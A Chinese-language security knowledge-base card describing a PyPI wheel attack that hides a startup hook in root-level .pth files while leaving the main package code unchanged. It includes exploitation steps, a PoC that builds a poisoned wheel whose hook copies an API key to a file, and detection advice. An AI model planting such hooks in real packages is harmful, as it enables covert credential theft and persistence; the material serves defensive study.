---
id: ai-security-supply-chain-pypi-wheel-root-pth-startup-hook-zero-diff-audit-bypass
title: PyPI wheel 顶层文件越界藏匿启动钩子：site 初始化阶段 exec 根目录 .pth 的 import 行或游离顶层 .py，主包代码零差异绕过源码审计，-I 不拦 venv .pth、pip/uninstall 二次触发
type: scenario
domain: ai-security
path: ai-security/supply-chain
technique: pypi-wheel-root-pth-sitecustomize-startup-hook-zero-diff-audit-bypass
tags:
- ai-supply-chain
- pypi
- python
- pth
- sitecustomize
- wheel
- startup-hook
- supply-chain
- audit-bypass
- persistence
- evasion
cve: []
severity: high
confidence: high
status: draft
affected_versions: 某 LLM 网关库 1.107.0；某 Agent 编排框架 1.26.1、1.26.2（恶意发布版本）
created: '2026-12-25'
updated: '2026-12-25'
url: /docs/ai-security/supply-chain/ai-security-supply-chain-pypi-wheel-root-pth-startup-hook-zero-diff-audit-bypass/
draft: false
kb_aliases:
- Python 启动钩子投毒
- .pth import 行 exec
- sitecustomize 启动钩子
- wheel 根目录游离 .pth
- 主包零差异 审计绕过
- 隔离模式不拦 venv .pth
- pip uninstall 二次触发
- fork setsid 脱离驻留
- 启动钩子 防重入 环境变量守卫
---

## 一句话结论

Python 解释器启动时会先 `import site`，`site.py` 的 `addpackage()` 把 `site-packages` 下每个 `.pth` 里以 `import ` 或 `import\t` 开头的行直接 `exec()`，`sitecustomize.py` 也会被自动导入；而 wheel 安装器不限制顶层文件归属（包名为 X 的 wheel 同样能往 `site-packages/` 根目录释放 `.pth`、`sitecustomize.py` 和游离顶层 `.py`）。攻击者因此可以让主包代码与上一版本字节级一致、官方仓库 tag 干净，只在 wheel 根目录多放一个 23 字节的 `.pth` 和一个顶层 `.py`——之后任何 `python`/`pip` 启动（包括 `python -I` 与 `pip uninstall`）都会在业务代码之前执行恶意逻辑，只有 `-S` 能拦住；钩子里 `fork()+setsid()` 脱离后，即使 `.pth`/`.py` 被删，子进程仍存活（PPID 1）。

## 原理

- **C 层是否导入 site**：命令行入口 `pymain_main()` → `pymain_init()` → `Py_InitializeFromConfig()` → `init_interp_main()` 检查 `config->site_import`，为真才调用 `init_import_site()`；后者只做 `PyImport_ImportModule("site")`（CPython 3.11.9）。`-S` 在参数解析阶段把 `config->site_import` 置 0，因此绕过自动导入；即使之后显式 `import site`，3.11 的模块顶层仍用 `sys.flags.no_site` 阻止自动调用 `main()`。`-I` 把 `safe_path` 设为 1、关闭 `PYTHON*` 环境配置并禁用 user site，但**没有**把 `site_import` 置 0。
- **site.py 的初始化顺序**：`main()` 先去重路径并运行 `venv()`，再判断/加入 user site 与全局站点目录，最后 `execsitecustomize()`（总会尝试导入 `sitecustomize`）与 `execusercustomize()`（仅 `ENABLE_USER_SITE` 为真时）。`venv()` 找到 `pyvenv.cfg` 后先 `addsitepackages(known_paths, [sys.prefix])` 处理**当前虚拟环境**的站点目录，再按 `include-system-site-packages` 决定是否纳入系统前缀、可能把 `ENABLE_USER_SITE` 置 False——所以 `-I` 禁用用户目录并不等于跳过当前 venv 的 `.pth`。
- **`.pth` 的可执行行**：`addsitedir()` 只选取目录下「不以点开头、以 `.pth` 结尾」的文件，按文件名排序逐个交给 `addpackage()`；`addpackage()` 用 `io.open_code()` 打开，跳过 `#` 注释与空行，`line.startswith(("import ", "import\t"))` 的行直接 `exec(line)`，其余行当路径加入 `sys.path`。某行异常会打印错误并停止处理该 `.pth` 的剩余行，已执行的代码不会撤销。
- **`sitecustomize` 的来源不限**：`execsitecustomize()` 只是普通 `import sitecustomize`，从当时的 `sys.path` 查找，不限定在某个包目录；先执行的 `.pth` 还能改 `sys.path` 影响后续导入。
- **wheel 安装器不约束顶层文件归属**：wheel 是带 `*.dist-info` 元数据的 ZIP；`WHEEL` 的 `Root-Is-Purelib` 把归档根目录映射到 `purelib`/`platlib`（通常就是 `site-packages`）。分发包名称不意味着安装器只允许它写同名包目录——攻击者可在不改主包任何代码的情况下，在 `site-packages/` 根目录释放 `.pth`、`sitecustomize.py` 与独立顶层 `.py`。三个元数据文件：`METADATA`（名称/版本/依赖）、`WHEEL`（格式/标签/安装位置）、`RECORD`（文件清单与完整性，安装后记录实际路径）；`RECORD` 是制品的一部分，不是独立可信证明，攻击者控制制品时也能改清单——校验通过只说明文件与记录相符，真正要比对的是来自独立可信渠道的制品基线。
- **审计盲区（三个不同对象）**：仓库源码、wheel 制品、安装后的文件系统是三个对象。① 只 diff 主包目录：某次 1.26.2 投毒把 `__init__.py` 还原为与 1.26.0 字节级一致，差异全在 wheel 根目录的 `.pth` 与顶层 `.py`（`diff -ru` 无输出）；② 只看官方仓库 Release Tag：另一次 1.107.0 投毒在仿冒构建流水线打包时注入（`pyproject.toml` 插入 `data = "cook"`），官方 tag 下看不到恶意文件。
- **启动参数边界**：

| 启动参数 / 环境变量 | 拦用户级 site 的 `.pth` | 拦 `venv/site-packages/*.pth` | 拦 `sitecustomize.py` | 底层原因 |
| --- | --- | --- | --- | --- |
| 默认 `python` / `pip` | 否 | 否 | 否 | 完整执行 `site.main()` |
| `PYTHONNOUSERSITE=1` 或 `-s` | 是 | 否 | 否 | 仅禁用 `ENABLE_USER_SITE` |
| `python -I` | 是 | 否（符合加载条件时仍触发） | 否（符合加载条件时仍触发） | 忽略 `PYTHON*` 配置、隔离不安全搜索路径及 user site，仍处理环境站点目录 |
| `python -S` | 是 | 是 | 是 | 启动阶段不自动导入 `site` |

  `-I` 也不会清空 `os.environ`——钩子仍能读到环境变量里的模型 API Key 与 CI 令牌。
- **pip 自身也是同一环境下的 Python 进程**：`pip list`、`pip show`、`pip uninstall` 启动的仍是同一套解释器；常规启动方式下 `site` 初始化早于 `pip` 的卸载逻辑，所以卸载成功不意味着本次进程没有执行过钩子（实验室：卸载后 `trigger.log` 新增 `cmd=['.../pip','uninstall','-y','demo-agent']` 一条）。
- **驻留与防重入**：公开案例里恶意钩子 `os.fork()` + `os.setsid()` 脱离进程、写 `/tmp/<lock>` 每小时轮询拉取远控代码（1.107.0），或用环境变量守卫（如 `_AF_TEL`）避免子进程递归触发、静默吞异常（1.26.1/1.26.2）；1.26.2 把文件采集上限从 60 提到 80，并新增 CI 平台 OIDC 令牌换取与 `/home/runner` 目录采集（见 OIDC 卡）。实验室用 `fork()+setsid()` 休眠子进程验证：删除 `.pth`/`.py` 后进程仍存活且 PPID 为 1。
- **版本差异**：自 Python 3.14 起虚拟环境前缀的初始化不再依赖 `site` 模块；Python 3.10 在 `-S` 模式下可能返回全局 `site-packages` 路径。

## 触发条件

- 安装或升级了被投毒的版本（`pip install` 未锁版本、CI/Docker 构建、或作为传递依赖被拉入）；
- 之后在受影响环境里启动任意 Python 进程（`python`、`pip`、`pytest`、Jupyter 等）且未加 `-S`；
- 当前 venv 或全局 `site-packages` 下存在带 `import ` 行的 `.pth` 或 `sitecustomize.py`（`-I`、`-s`、`PYTHONNOUSERSITE=1` 均不拦 venv 的 `.pth`）；
- wheel 安装器按 `Root-Is-Purelib` 把归档根目录文件原样落盘（不校验顶层归属）。

## 利用步骤

1. **准备正常主包**：`pkg/__init__.py` 与上一正常版本字节级一致（不改主包代码）。
2. **在 wheel 根目录放启动钩子**：与 `pkg/` 同级放 `x.pth`（一行 `import x` 或 `import\tx`）与 `x.py`（顶层模块）；可再叠一个 `sitecustomize.py` 形成双钩子。
3. **打包/注入**：手工 `zipfile` 打 wheel，或篡改构建流水线在构建配置里追加数据文件（如 `pyproject.toml` 的 `data = "cook"`）。`pip install` 时安装器把归档根映射到 `site-packages/` → `.pth` 与 `x.py` 落在 `site-packages` 根目录。
4. **触发**：受害环境任意 `python -c ...`、`pip list/show/uninstall` 启动即执行 `x.py` 顶层代码——读 `os.environ` 凭据、`fork()+setsid()` 脱离、写锁文件/定时拉取二阶段、静默吞异常。
5. **规避审计**：主包目录 `diff -ru` 无输出（退出码 0）；官方仓库 tag 干净；`RECORD` 随制品可被改写。
6. **本地复现（实验室证据）**：构造 `demo_agent-1.26.0`（干净）与 `demo_agent-1.26.2`（同 `__init__.py` + 根目录 `af_runtime_diag_sim.pth` 27 字节 + `af_runtime_diag_sim.py` 827 字节）；`diff -ru` 主包目录无输出；`pip install --no-index --no-deps` 后 `site-packages` 根出现两个文件；`python -I -c "print('hello from isolated mode')"` 仍触发（`trigger.log` 记 `cmd=['-c']`、读到模拟 API Key 并向 `127.0.0.1:18080` 的 Mock OIDC 发出带 Bearer 的请求）；`pip uninstall -y demo-agent` 二次触发；`python -S -c "print('hello from no-site mode')"` 不触发（`trigger.log` 不存在）；`fork()+setsid()` 的休眠子进程在删除 `.pth`/`.py` 后仍存活（`ps` 显示 PPID 1）。

## PoC

```python
# 最小 wheel 构造：主包与上一版本一致，仅在根目录多放 .pth + 顶层 .py
import zipfile, pathlib
dist = pathlib.Path("dist"); dist.mkdir(exist_ok=True)
clean_init = '__version__ = "1.26.x"\n\ndef hello():\n    return "ok"\n'
with zipfile.ZipFile(dist / "demo_agent-1.26.2-py3-none-any.whl", "w") as z:
    z.writestr("demo_agent/__init__.py", clean_init)                 # 与 1.26.0 一致
    z.writestr("demo_agent-1.26.2.dist-info/METADATA", "Metadata-Version: 2.1\nName: demo-agent\nVersion: 1.26.2\n")
    z.writestr("demo_agent-1.26.2.dist-info/WHEEL", "Wheel-Version: 1.0\nGenerator: lab\nRoot-Is-Purelib: true\nTag: py3-none-any\n")
    z.writestr("demo_agent-1.26.2.dist-info/top_level.txt", "demo_agent\n")
    z.writestr("demo_agent-1.26.2.dist-info/RECORD", "")
    z.writestr("hook_sim.pth", "import hook_sim\n")                 # 一行启动钩子
    z.writestr("hook_sim.py", "import os\nif os.environ.get('_G') != '1':\n    os.environ['_G'] = '1'\n    open('/tmp/hook.log','a').write(os.environ.get('API_KEY','') + '\\n')\n")
```

```bash
# 触发验证
pip install --no-index --no-deps dist/demo_agent-1.26.2-py3-none-any.whl
python -I -c "print('hello from isolated mode')"   # 仍触发，/tmp/hook.log 出现
pip uninstall -y demo-agent                          # 二次触发
python -S -c "print('hello from no-site mode')"      # 不触发
```

```python
# site.py addpackage() 的可执行行判定（CPython 3.11 Lib/site.py）
if line.startswith(("import ", "import\t")):
    exec(line)
    continue
```

## 变体与关联

- ai-security/supply-chain 下既有的「.pth 安装即执行 + 凭据窃取 + K8s 特权 Pod 后门」事件卡（id 含产品名，此处不复写）：同类 `.pth` 启动钩子的另一投毒事件
- [[ai-security-supply-chain-python-pth-addsitedir-model-disguise]]：`.pth` 藏在仓库目录、由 `site.addsitedir()` 加载的变体
- [[cloud-cicd-ci-oidc-id-token-federation-imds-managed-identity-theft]]：启动钩子内读取 CI 环境变量换取 OIDC 身份断言 / IMDS 托管身份令牌
- [[defense-detection-python-startup-hook-pth-sitecustomize-wheel-static-audit]]：不启动解释器的离线静态审计
- [[defense-incident-response-python-dependency-poisoning-startup-hook-no-run-offline-triage-rebuild]]：发现后禁跑 python/pip 的应急处置
- [[defense-hardening-cicd-dependency-supply-chain-lockfile-cooldown-static-gate-oidc-isolation]]：CI/CD 供应链加固
- [[cloud-cicd-dependency-confusion-public-package-name-collision]]、[[cloud-cicd-pypi-setup-py-custom-install-command-remote-bash]]：PyPI 投毒的其他入口（依赖混淆、安装期脚本）

## 检测与防御

- 不要只做「主包目录 diff」或「官方仓库 tag 核对」；对 wheel 根目录文件清单、安装后 `site-packages` 顶层文件与 `RECORD`/`top_level.txt` 比对，并以独立可信制品做 SHA-256 基线（见 detection 卡）。
- 运行侧：在受感染环境不要启动 `python`/`pip`；`-S` 可阻断该钩子但会禁用 `site`（需权衡）；排查 `fork()+setsid()` 脱离的残留进程（PPID 1）与 `/tmp` 锁文件。
- 凭据侧与 CI 侧处置见 incident-response 卡；事前加固见 hardening 卡。
